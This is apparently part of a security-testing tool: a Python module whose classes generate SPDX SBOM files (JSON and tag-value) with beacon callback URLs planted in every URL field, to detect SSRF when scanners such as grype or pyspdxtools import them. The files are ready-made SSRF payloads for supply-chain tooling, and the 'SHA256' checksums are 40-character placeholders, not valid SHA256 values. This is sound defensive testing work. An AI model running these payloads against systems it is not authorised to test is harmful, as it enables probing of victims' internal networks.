"""SPDX SBOM payloads.

SPDX (Software Package Data Exchange) is an ISO standard for communicating
software bill of materials information. SPDX files contain download locations,
external document references, and package URLs that tools may fetch during analysis.
"""
import json
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class SPDXDownloadLocation(BaseGenerator):
    """
    SSRF via SPDX package downloadLocation fields.

    SPDX files include downloadLocation URLs for packages that dependency
    analysis tools, security scanners, and SBOM validators may fetch.
    """

    category = "spdx"
    name = "download-location"
    description = "SSRF via SPDX downloadLocation URLs"
    tags = ["ssrf", "sbom", "spdx", "supply-chain"]
    output_file = "sbom.spdx.json"

    def generate(self):
        spdx = {
            "spdxVersion": "SPDX-2.3",
            "dataLicense": "CC0-1.0",
            "SPDXID": "SPDXRef-DOCUMENT",
            "name": "example-sbom",
            "documentNamespace": "https://example.com/sbom/example-1.0",
            "creationInfo": {
                "created": "2024-01-01T00:00:00Z",
                "creators": ["Tool: build-canary-1.0"],
            },
            "packages": [
                {
                    "SPDXID": "SPDXRef-Package-1",
                    "name": "example-package",
                    "versionInfo": "1.0.0",
                    "downloadLocation": self.beacon.url("spdx", "download-pkg1"),
                    "filesAnalyzed": False,
                },
                {
                    "SPDXID": "SPDXRef-Package-2",
                    "name": "secondary-package",
                    "versionInfo": "2.0.0",
                    "downloadLocation": self.beacon.url("spdx", "download-pkg2"),
                    "filesAnalyzed": False,
                },
            ],
            "relationships": [
                {
                    "spdxElementId": "SPDXRef-DOCUMENT",
                    "relatedSpdxElement": "SPDXRef-Package-1",
                    "relationshipType": "DESCRIBES",
                }
            ],
        }
        return [GeneratedFile(path=self.output_file, content=json.dumps(spdx, indent=2))]

    def trigger_command(self) -> str:
        return "SPDX consumer command: grype sbom:sbom.spdx.json; importers may resolve downloadLocation URLs"


@register
class SPDXExternalDocRef(BaseGenerator):
    """
    SSRF via SPDX externalDocumentRefs.

    SPDX supports references to external SPDX documents that tools may
    fetch to resolve cross-document relationships.
    """

    category = "spdx"
    name = "external-doc"
    description = "SSRF via SPDX externalDocumentRefs URLs"
    tags = ["ssrf", "sbom", "spdx", "supply-chain"]
    output_file = "sbom.spdx.json"

    def generate(self):
        spdx = {
            "spdxVersion": "SPDX-2.3",
            "dataLicense": "CC0-1.0",
            "SPDXID": "SPDXRef-DOCUMENT",
            "name": "main-sbom",
            "documentNamespace": "https://example.com/sbom/main-1.0",
            "creationInfo": {
                "created": "2024-01-01T00:00:00Z",
                "creators": ["Tool: build-canary-1.0"],
            },
            "externalDocumentRefs": [
                {
                    "externalDocumentId": "DocumentRef-external-1",
                    "spdxDocument": self.beacon.url("spdx", "external-doc-1"),
                    "checksum": {
                        "algorithm": "SHA256",
                        "checksumValue": "da39a3ee5e6b4b0d3255bfef95601890afd80709",
                    },
                },
                {
                    "externalDocumentId": "DocumentRef-external-2",
                    "spdxDocument": self.beacon.url("spdx", "external-doc-2"),
                    "checksum": {
                        "algorithm": "SHA256",
                        "checksumValue": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4",
                    },
                },
            ],
            "packages": [
                {
                    "SPDXID": "SPDXRef-Package",
                    "name": "main-package",
                    "versionInfo": "1.0.0",
                    "downloadLocation": "NOASSERTION",
                    "filesAnalyzed": False,
                }
            ],
            "relationships": [
                {
                    "spdxElementId": "SPDXRef-DOCUMENT",
                    "relatedSpdxElement": "SPDXRef-Package",
                    "relationshipType": "DESCRIBES",
                },
                {
                    "spdxElementId": "SPDXRef-Package",
                    "relatedSpdxElement": "DocumentRef-external-1:SPDXRef-ExternalPkg",
                    "relationshipType": "DEPENDS_ON",
                },
            ],
        }
        return [GeneratedFile(path=self.output_file, content=json.dumps(spdx, indent=2))]

    def trigger_command(self) -> str:
        return "SPDX consumer command: grype sbom:sbom.spdx.json; importers may resolve externalDocumentRefs"


@register
class SPDXExternalRef(BaseGenerator):
    """
    SSRF via SPDX package externalRefs.

    SPDX packages can include external references (security advisories,
    package URLs, etc.) that tools may dereference.
    """

    category = "spdx"
    name = "external-ref"
    description = "SSRF via SPDX externalRefs URLs"
    tags = ["ssrf", "sbom", "spdx", "supply-chain"]
    output_file = "sbom.spdx.json"

    def generate(self):
        spdx = {
            "spdxVersion": "SPDX-2.3",
            "dataLicense": "CC0-1.0",
            "SPDXID": "SPDXRef-DOCUMENT",
            "name": "extref-sbom",
            "documentNamespace": "https://example.com/sbom/extref-1.0",
            "creationInfo": {
                "created": "2024-01-01T00:00:00Z",
                "creators": ["Tool: build-canary-1.0"],
            },
            "packages": [
                {
                    "SPDXID": "SPDXRef-Package",
                    "name": "referenced-package",
                    "versionInfo": "1.0.0",
                    "downloadLocation": "NOASSERTION",
                    "filesAnalyzed": False,
                    "externalRefs": [
                        {
                            "referenceCategory": "SECURITY",
                            "referenceType": "advisory",
                            "referenceLocator": self.beacon.url("spdx", "security-advisory"),
                        },
                        {
                            "referenceCategory": "SECURITY",
                            "referenceType": "url",
                            "referenceLocator": self.beacon.url("spdx", "security-url"),
                        },
                        {
                            "referenceCategory": "PACKAGE-MANAGER",
                            "referenceType": "npm",
                            "referenceLocator": self.beacon.url("spdx", "npm-ref"),
                        },
                        {
                            "referenceCategory": "OTHER",
                            "referenceType": "website",
                            "referenceLocator": self.beacon.url("spdx", "website-ref"),
                        },
                    ],
                }
            ],
            "relationships": [
                {
                    "spdxElementId": "SPDXRef-DOCUMENT",
                    "relatedSpdxElement": "SPDXRef-Package",
                    "relationshipType": "DESCRIBES",
                }
            ],
        }
        return [GeneratedFile(path=self.output_file, content=json.dumps(spdx, indent=2))]

    def trigger_command(self) -> str:
        return "SPDX consumer command: grype sbom:sbom.spdx.json; scanners may resolve externalRefs URLs"


@register
class SPDXHomepage(BaseGenerator):
    """
    SSRF via SPDX package homepage URLs.

    SPDX packages can include homepage URLs that SBOM visualization
    tools and validators may fetch.
    """

    category = "spdx"
    name = "homepage"
    description = "SSRF via SPDX homepage and sourceInfo URLs"
    tags = ["ssrf", "sbom", "spdx", "supply-chain"]
    output_file = "sbom.spdx.json"

    def generate(self):
        spdx = {
            "spdxVersion": "SPDX-2.3",
            "dataLicense": "CC0-1.0",
            "SPDXID": "SPDXRef-DOCUMENT",
            "name": "homepage-sbom",
            "documentNamespace": "https://example.com/sbom/homepage-1.0",
            "creationInfo": {
                "created": "2024-01-01T00:00:00Z",
                "creators": ["Tool: build-canary-1.0"],
            },
            "packages": [
                {
                    "SPDXID": "SPDXRef-Package",
                    "name": "homepage-package",
                    "versionInfo": "1.0.0",
                    "downloadLocation": "NOASSERTION",
                    "filesAnalyzed": False,
                    "homepage": self.beacon.url("spdx", "homepage"),
                    "sourceInfo": f"Source available at {self.beacon.url('spdx', 'source-info')}",
                }
            ],
            "relationships": [
                {
                    "spdxElementId": "SPDXRef-DOCUMENT",
                    "relatedSpdxElement": "SPDXRef-Package",
                    "relationshipType": "DESCRIBES",
                }
            ],
        }
        return [GeneratedFile(path=self.output_file, content=json.dumps(spdx, indent=2))]

    def trigger_command(self) -> str:
        return "SPDX consumer command: grype sbom:sbom.spdx.json; importers may resolve homepage/sourceInfo URLs"


@register
class SPDXTagValue(BaseGenerator):
    """
    SSRF via SPDX tag-value format.

    SPDX also supports a tag-value text format that many older tools
    still parse and process.
    """

    category = "spdx"
    name = "tag-value"
    description = "SSRF via SPDX tag-value format URLs"
    tags = ["ssrf", "sbom", "spdx", "supply-chain"]
    output_file = "sbom.spdx"

    def generate(self):
        content = f"""SPDXVersion: SPDX-2.3
DataLicense: CC0-1.0
SPDXID: SPDXRef-DOCUMENT
DocumentName: tagvalue-sbom
DocumentNamespace: https://example.com/sbom/tagvalue-1.0
Creator: Tool: build-canary-1.0
Created: 2024-01-01T00:00:00Z

ExternalDocumentRef: DocumentRef-ext {self.beacon.url("spdx", "tv-external-doc")} SHA256: da39a3ee5e6b4b0d3255bfef95601890afd80709

PackageName: tagvalue-package
SPDXID: SPDXRef-Package
PackageVersion: 1.0.0
PackageDownloadLocation: {self.beacon.url("spdx", "tv-download")}
PackageHomePage: {self.beacon.url("spdx", "tv-homepage")}
FilesAnalyzed: false
PackageVerificationCode: da39a3ee5e6b4b0d3255bfef95601890afd80709 (excludes: ./exclude.asm)
ExternalRef: SECURITY advisory {self.beacon.url("spdx", "tv-advisory")}
ExternalRef: OTHER url {self.beacon.url("spdx", "tv-other")}

Relationship: SPDXRef-DOCUMENT DESCRIBES SPDXRef-Package
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "SPDX consumer command: pyspdxtools -i sbom.spdx; importers may resolve tag-value URLs"


@register
class SPDXCombined(MultiFileGenerator):
    """
    Combined SPDX payloads in both JSON and tag-value formats.

    Provides comprehensive coverage with multiple URL fields across
    both supported SPDX formats.
    """

    category = "spdx"
    name = "combined"
    description = "Combined SSRF via SPDX JSON + tag-value with multiple URL types"
    tags = ["ssrf", "sbom", "spdx", "supply-chain", "combined"]
    output_file = "sbom.spdx.json"

    def generate(self):
        # JSON format
        json_spdx = {
            "spdxVersion": "SPDX-2.3",
            "dataLicense": "CC0-1.0",
            "SPDXID": "SPDXRef-DOCUMENT",
            "name": "combined-sbom",
            "documentNamespace": "https://example.com/sbom/combined-1.0",
            "creationInfo": {
                "created": "2024-01-01T00:00:00Z",
                "creators": ["Tool: build-canary-1.0"],
            },
            "externalDocumentRefs": [
                {
                    "externalDocumentId": "DocumentRef-external-1",
                    "spdxDocument": self.beacon.url("spdx", "external-doc-1"),
                    "checksum": {
                        "algorithm": "SHA256",
                        "checksumValue": "da39a3ee5e6b4b0d3255bfef95601890afd80709",
                    },
                },
                {
                    "externalDocumentId": "DocumentRef-external-2",
                    "spdxDocument": self.beacon.url("spdx", "external-doc-2"),
                    "checksum": {
                        "algorithm": "SHA256",
                        "checksumValue": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4",
                    },
                },
            ],
            "packages": [
                {
                    "SPDXID": "SPDXRef-Package-1",
                    "name": "combined-package-1",
                    "versionInfo": "1.0.0",
                    "downloadLocation": self.beacon.url("spdx", "download-pkg1"),
                    "filesAnalyzed": False,
                },
                {
                    "SPDXID": "SPDXRef-Package-2",
                    "name": "combined-package-2",
                    "versionInfo": "2.0.0",
                    "downloadLocation": self.beacon.url("spdx", "download-pkg2"),
                    "filesAnalyzed": False,
                },
                {
                    "SPDXID": "SPDXRef-Package-3",
                    "name": "combined-package-3",
                    "versionInfo": "3.0.0",
                    "downloadLocation": "NOASSERTION",
                    "homepage": self.beacon.url("spdx", "homepage"),
                    "sourceInfo": f"Source available at {self.beacon.url('spdx', 'source-info')}",
                    "filesAnalyzed": False,
                    "externalRefs": [
                        {
                            "referenceCategory": "SECURITY",
                            "referenceType": "advisory",
                            "referenceLocator": self.beacon.url("spdx", "security-advisory"),
                        },
                        {
                            "referenceCategory": "SECURITY",
                            "referenceType": "url",
                            "referenceLocator": self.beacon.url("spdx", "security-url"),
                        },
                        {
                            "referenceCategory": "PACKAGE-MANAGER",
                            "referenceType": "npm",
                            "referenceLocator": self.beacon.url("spdx", "npm-ref"),
                        },
                        {
                            "referenceCategory": "OTHER",
                            "referenceType": "website",
                            "referenceLocator": self.beacon.url("spdx", "website-ref"),
                        },
                    ],
                }
            ],
            "relationships": [
                {
                    "spdxElementId": "SPDXRef-DOCUMENT",
                    "relatedSpdxElement": "SPDXRef-Package-1",
                    "relationshipType": "DESCRIBES",
                }
            ],
        }

        # Tag-value format
        tv_content = f"""SPDXVersion: SPDX-2.3
DataLicense: CC0-1.0
SPDXID: SPDXRef-DOCUMENT
DocumentName: combined-tv-sbom
DocumentNamespace: https://example.com/sbom/combined-tv-1.0
Creator: Tool: build-canary-1.0
Created: 2024-01-01T00:00:00Z

ExternalDocumentRef: DocumentRef-ext {self.beacon.url("spdx", "tv-external-doc")} SHA256: da39a3ee5e6b4b0d3255bfef95601890afd80709

PackageName: combined-tv-package
SPDXID: SPDXRef-Package
PackageVersion: 1.0.0
PackageDownloadLocation: {self.beacon.url("spdx", "tv-download")}
PackageHomePage: {self.beacon.url("spdx", "tv-homepage")}
FilesAnalyzed: false
ExternalRef: SECURITY advisory {self.beacon.url("spdx", "tv-advisory")}
ExternalRef: OTHER url {self.beacon.url("spdx", "tv-other")}

Relationship: SPDXRef-DOCUMENT DESCRIBES SPDXRef-Package
"""
        return [
            GeneratedFile(path="sbom.spdx.json", content=json.dumps(json_spdx, indent=2)),
            GeneratedFile(path="sbom.spdx", content=tv_content),
        ]

    def trigger_command(self) -> str:
        return "SPDX consumer command: grype sbom:sbom.spdx.json; pyspdxtools -i sbom.spdx"
